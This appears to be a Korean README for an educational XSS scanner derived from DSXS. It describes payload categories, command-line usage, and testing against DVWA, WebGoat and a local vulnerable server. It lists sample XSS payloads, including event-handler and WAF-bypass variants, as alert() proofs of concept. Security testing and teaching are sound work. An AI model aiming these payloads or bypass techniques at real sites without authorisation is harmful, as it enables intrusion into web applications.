# Enhanced DSXS (Damn Small XSS Scanner) - Week 1

[![Python 3.x](https://img.shields.io/badge/python-3.x-yellow.svg)](https://www.python.org/) 
[![License](https://img.shields.io/badge/license-Public_domain-red.svg)](https://wiki.creativecommons.org/wiki/Public_domain)
[![Version](https://img.shields.io/badge/version-1.0.0-blue.svg)]()

## 📋 개요

**Enhanced DSXS**는 원본 Damn Small XSS Scanner의 개선된 버전으로, 다양한 XSS 페이로드, 개선된 코드 구조, 향상된 탐지 기능을 제공합니다. 이 프로젝트는 단순한 100줄 스캐너에서 포괄적인 XSS 테스트 도구로의 진화를 보여줍니다.

## 🚀 주요 개선사항

### 1. **다양한 XSS 페이로드 카테고리**
- **Basic**: 기본 XSS 페이로드 (`<script>`, `<img>`, `<svg>`)
- **Encoded**: HTML, URL, Hex, Unicode, Base64 인코딩된 페이로드
- **Event Handlers**: 다양한 이벤트 기반 XSS (`onerror`, `onload`, `onfocus`)
- **SVG**: SVG 기반 XSS 공격
- **CSS**: CSS 인젝션 기법
- **JavaScript**: 고급 JavaScript 기반 XSS
- **HTML5**: 현대적인 HTML5 태그 기반 XSS
- **WAF Bypass**: 웹 애플리케이션 방화벽 우회 기법
- **Polyglot**: 다중 컨텍스트 폴리글롯 페이로드

### 2. **개선된 코드 구조**
- **클래스 기반 설계**: 모듈화되고 유지보수 가능한 코드
- **타입 힌팅**: Python 3.6+ 타입 어노테이션
- **데이터 구조**: `XSSPayload`, `ScanResult` 클래스
- **관심사 분리**: 페이로드 생성, 스캔, 분석의 분리

### 3. **향상된 탐지 시스템**
- **직접 반사 탐지**: 응답에서 페이로드를 직접 식별
- **컨텍스트 인식 분석**: 다양한 컨텍스트를 위한 9가지 정규식 패턴
- **필터링 수준 분석**: "필터링 없음" vs "일부 필터링"
- **신뢰도 점수**: "높음", "중간" 신뢰도 수준

### 4. **구조화된 출력**
- **JSON 보고서**: 기계가 읽을 수 있는 스캔 결과
- **카테고리 분류**: 페이로드 타입별 정리
- **상세한 컨텍스트**: 파라미터, 메서드, 필터링 수준 정보

## 📁 프로젝트 구조

```
week1/
├── README.md                 # 이 파일
├── dsxs_improved.py         # 개선된 XSS 스캐너
├── test_server.py           # XSS 테스트용 서버
├── results.json             # 샘플 스캔 결과
└── docs/                    # 추가 문서
    ├── payloads.md          # 페이로드 문서
    ├── usage.md             # 사용법 예제
    └── comparison.md        # 원본 vs 개선본 비교
```

## 🛠️ 설치

### 필요 조건
- Python 3.6 이상
- 추가 의존성 불필요 (표준 라이브러리만 사용)

### 설정
```bash
# 프로젝트 클론 또는 다운로드
cd week1

# 스캐너 실행 권한 부여
chmod +x dsxs_improved.py

# 스캐너 실행
python3 dsxs_improved.py -h
```

## 🎯 사용법

### 기본 사용법
```bash
# 기본 스캔
python3 dsxs_improved.py -u "http://target.com/page.php?id=1"

# 특정 카테고리로 스캔
python3 dsxs_improved.py -u "http://target.com" --categories "basic,encoded,event_handlers"

# 모든 카테고리로 스캔
python3 dsxs_improved.py -u "http://target.com" --categories "basic,encoded,event_handlers,svg,css,javascript,html5,waf_bypass,polyglot"
```

### 고급 사용법
```bash
# POST 파라미터 스캔
python3 dsxs_improved.py -u "http://target.com/search.php" --data "query=test"

# 결과를 JSON 파일로 저장
python3 dsxs_improved.py -u "http://target.com" --output results.json

# 프록시 사용
python3 dsxs_improved.py -u "http://target.com" --proxy "http://127.0.0.1:8080"

# 커스텀 헤더
python3 dsxs_improved.py -u "http://target.com" --cookie "session=abc123" --user-agent "CustomUA"
```

### 로컬 테스트
```bash
# 테스트 서버 시작
python3 test_server.py

# 테스트 서버 스캔
python3 dsxs_improved.py -u "http://localhost:8080/?id=test" --categories "basic,encoded"
```

## 📊 페이로드 카테고리

### 기본 페이로드
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
javascript:alert('XSS')
<iframe src=javascript:alert('XSS')>
```

### 인코딩된 페이로드
```html
<!-- HTML 인코딩 -->
&lt;script&gt;alert('XSS')&lt;/script&gt;

<!-- URL 인코딩 -->
%3Cscript%3Ealert('XSS')%3C/script%3E

<!-- Hex 인코딩 -->
\x3Cscript\x3Ealert('XSS')\x3C/script\x3E

<!-- Unicode 인코딩 -->
\u003Cscript\u003Ealert('XSS')\u003C/script\u003E

<!-- Base64 인코딩 -->
PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=
```

### 이벤트 핸들러 페이로드
```html
<img src=x onerror=alert('XSS')>
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<select onfocus=alert('XSS') autofocus>
<textarea onfocus=alert('XSS') autofocus>
<keygen onfocus=alert('XSS') autofocus>
<video onloadstart=alert('XSS')>
<audio onloadstart=alert('XSS')>
<details open ontoggle=alert('XSS')>
```

### WAF 우회 페이로드
```html
<!-- 대소문자 변형 -->
<ScRiPt>alert('XSS')</ScRiPt>

<!-- 문자열 조작 -->
alert('XSS'.replace(/X/g,'X'))
alert(/XSS/.source)
alert('XSS'.split('').join(''))
alert('XSS'.substr(0,3))
alert('XSS'.charAt(0)+'XSS'.charAt(1)+'XSS'.charAt(2))
```

## 📈 비교: 원본 vs 개선본

| 기능 | 원본 DSXS | 개선된 DSXS |
|------|-----------|-------------|
| **코드 라인 수** | ~100 | ~500 |
| **페이로드 수** | 5개 기본 | 50+개 다양 |
| **카테고리** | 없음 | 9개 카테고리 |
| **코드 구조** | 단일 파일 | 클래스 기반 |
| **탐지** | 기본 패턴 | 컨텍스트 인식 |
| **출력** | 콘솔만 | JSON + 콘솔 |
| **타입 안전성** | 없음 | 전체 타입 힌팅 |
| **확장성** | 제한적 | 고도로 모듈화 |

## 🔍 샘플 출력

### 콘솔 출력
```
Damn Small XSS Scanner (DSXS) Enhanced #v1.0.0
 by: Enhanced by AI Assistant

* scanning GET parameter 'id'
 (i) GET parameter 'id' appears to be XSS vulnerable (direct reflection, some filtering, medium confidence)
  (o) Payload: <script>alert('XSS')</script>
  (o) Category: basic

scan results: 1 vulnerabilities found
```

### JSON Output
```json
[
  {
    "parameter": "id",
    "method": "GET",
    "payload": "<script>alert('XSS')</script>",
    "context": "direct reflection",
    "filtering": "some",
    "confidence": "medium",
    "category": "basic"
  }
]
```

## 🧪 테스트

### 테스트 서버
포함된 `test_server.py`는 테스트용 취약한 웹 애플리케이션을 제공합니다:

```bash
# 테스트 서버 시작
python3 test_server.py

# 테스트 URL
# GET:  http://localhost:8080/?id=test
# POST: http://localhost:8080/ (폼 사용)
```

### 실제 환경 테스트
```bash
# DVWA (Damn Vulnerable Web Application)
python3 dsxs_improved.py -u "http://localhost/dvwa/vulnerabilities/xss_r/?name=test"

# WebGoat
python3 dsxs_improved.py -u "http://localhost:8080/WebGoat/start.mvc#lesson/CrossSiteScripting.lesson/1"

# 온라인 XSS 플레이그라운드
python3 dsxs_improved.py -u "https://xss.pwnfunction.com/?name=test"
```

## 🔧 설정

### 페이로드 카테고리
`--categories`로 사용 가능한 카테고리를 지정할 수 있습니다:
- `basic`: 기본 XSS 페이로드
- `encoded`: 인코딩된 페이로드
- `event_handlers`: 이벤트 핸들러 페이로드
- `svg`: SVG 기반 페이로드
- `css`: CSS 인젝션 페이로드
- `javascript`: JavaScript 기반 페이로드
- `html5`: HTML5 페이로드
- `waf_bypass`: WAF 우회 페이로드
- `polyglot`: 폴리글롯 페이로드

### HTTP 헤더
- `--cookie`: HTTP Cookie 헤더
- `--user-agent`: HTTP User-Agent 헤더
- `--referer`: HTTP Referer 헤더
- `--proxy`: HTTP 프록시 주소

## 📚 학습 목표

이 개선된 DSXS는 다음을 보여줍니다:

1. **코드 진화**: 기능을 유지하면서 기존 코드를 개선하는 방법
2. **모듈화 설계**: 더 나은 유지보수를 위한 클래스 기반 아키텍처
3. **타입 안전성**: 더 나은 코드 품질을 위한 Python 타입 힌팅
4. **확장성**: 새로운 페이로드 카테고리 추가의 용이성
5. **테스트**: 취약한 애플리케이션을 통한 포괄적인 테스트
6. **문서화**: 명확한 문서화와 예제

## 🤝 기여

이 프로젝트는 교육 목적으로 열려있습니다. 자유롭게:
- 새로운 페이로드 카테고리 추가
- 탐지 알고리즘 개선
- 에러 처리 향상
- 새로운 출력 형식 추가

## 📄 라이선스

Public domain (FREE) - 원본 DSXS와 동일

## 🙏 감사의 말

- **원본 DSXS**: Miroslav Stampar (@stamparm)
- **개선된 버전**: 교육 목적의 AI 어시스턴트
- **테스트 서버**: 테스트를 위한 커스텀 구현

## 🔗 관련 프로젝트

- [원본 DSXS](https://github.com/stamparm/DSXS)
- [DVWA](https://github.com/digininja/DVWA)
- [WebGoat](https://github.com/WebGoat/WebGoat)
- [XSS Playground](https://xss.pwnfunction.com/)

---

**참고**: 이 도구는 교육 및 승인된 테스트 목적으로만 사용됩니다. 웹 애플리케이션을 테스트하기 전에 항상 권한을 확인하세요.
